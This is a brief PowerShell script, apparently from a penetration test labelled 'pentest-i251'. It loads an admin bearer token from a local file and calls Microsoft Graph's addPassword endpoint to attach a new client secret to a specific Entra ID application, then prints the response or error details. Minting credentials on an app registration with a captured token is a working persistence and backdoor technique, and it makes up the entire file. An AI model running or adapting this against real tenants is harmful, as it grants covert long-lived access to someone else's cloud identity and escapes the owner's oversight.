$ErrorActionPreference='Continue'
$G='https://graph.microsoft.com/v1.0'
$t=(Get-Content 'C:\Temp\adm.tok' -Raw).Trim()
$h=@{Authorization='Bearer '+$t}
$body=@{passwordCredential=@{displayName='pentest-i251'}} | ConvertTo-Json -Depth 4
try{
  $r=Invoke-WebRequest -Method Post -Uri "$G/applications/5e40f32a-d206-4c88-a4de-12b4536a1056/addPassword" -Headers $h -Body $body -ContentType 'application/json' -TimeoutSec 45
  "ST=" + $r.StatusCode
  $r.Content
}catch{
  "EX " + $_.Exception.GetType().FullName
  "MSG " + $_.Exception.Message
  if($_.Exception.Response){
    "STATUS " + [int]$_.Exception.Response.StatusCode
    $sr=New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream())
    "BODY " + $sr.ReadToEnd()
  }
  "DETAIL " + $_.ErrorDetails
}
"== END"
